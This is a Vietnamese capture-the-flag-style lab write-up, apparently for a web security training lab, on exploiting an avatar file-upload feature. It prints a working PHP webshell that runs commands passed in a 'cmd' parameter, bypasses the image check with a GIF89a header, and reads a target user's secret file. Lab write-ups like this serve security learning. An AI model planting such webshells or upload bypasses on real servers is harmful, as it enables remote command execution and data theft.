<img width="755" height="491" alt="image" src="https://github.com/user-attachments/assets/4f0f0910-94b9-4b43-9583-231afe87e9a2" />

# Tổng Quan

Đầu tiên ta đăng nhập với tài khoản wiener và mật khẩu peter được cấp từ trước

Sau khi đăng nhập,ta thấy có chức năng Upload Avatar có khả năng là File Upload Vuln

Mục tiêu của ta là đọc được nội dung của `/home/carlos/secret`

# Khai thác 
Đầu tiên ta thử upload 1 file php thông thường có chứa đoạn code webshell simple</br>
`webshell.php`:
```
<html>

<body>
    <form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
        <input type="TEXT" name="cmd" autofocus id="cmd" size="80">
        <input type="SUBMIT" value="Execute">
    </form>
    <pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>

</html>
```

<img width="713" height="539" alt="image" src="https://github.com/user-attachments/assets/99052585-cca1-42b4-bc76-3decef2fff9b" />

Ta bấm upload:

<img width="1267" height="669" alt="image" src="https://github.com/user-attachments/assets/baf8379b-f8c4-4421-bd74-44f8b4df620b" />

Lúc này nó sinh lỗi: "Error: file is not a valid image Sorry, there was an error uploading your file." Ta thử dùng cách bypass bằng cách thêm extension `.png` ngay sau file `.php`

<img width="2559" height="1464" alt="image" src="https://github.com/user-attachments/assets/e3a86cde-ce08-44ef-95c4-c664ce1ba5e2" />

Ta bấm upload:

<img width="2559" height="1461" alt="image" src="https://github.com/user-attachments/assets/15b56e28-b730-4aad-ba6f-107bdbfcf2ad" />

Lúc này nó vẫn sinh ra lỗi y hệt lúc tải php mặc dù về bản chất extension là file ảnh `.png` 

Lúc này ta sẽ thử một cách khác,ta sẽ thử thêm header `GIF89a` trong nội dung của file</br>
`webshell.php`:
```
GIF89a
<html>

<body>
    <form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
        <input type="TEXT" name="cmd" autofocus id="cmd" size="80">
        <input type="SUBMIT" value="Execute">
    </form>
    <pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>

</html>
```
Ta thử upload lại file:

<img width="2517" height="1338" alt="image" src="https://github.com/user-attachments/assets/9f27ffb4-02a8-4a04-9a61-649632b64f64" />

Ta bấm upload:

<img width="2559" height="1465" alt="image" src="https://github.com/user-attachments/assets/aa512a8b-6522-4734-9507-91e99b8e793b" />

Vậy là ta đã thành công upload file `webshell.php`</br>

Ta tiến hành thử truy cập vào file `webshell.php`:
<img width="1279" height="734" alt="image" src="https://github.com/user-attachments/assets/3b761a48-6206-49c2-80d6-259af6e8efe8" />

Ta gõ `cat /home/carlos/secret`:

<img width="2559" height="1471" alt="image" src="https://github.com/user-attachments/assets/3c1f68f8-11bd-487f-8c8e-92e606cfd058" />

Vậy là ta biết được nội dung của file secret là: `s2SZsb5bHA7SmJrvqoypexM0OycrqgFL`

<img width="2507" height="1347" alt="image" src="https://github.com/user-attachments/assets/9b32180b-0135-4767-9128-0ae1bcf3fd18" />
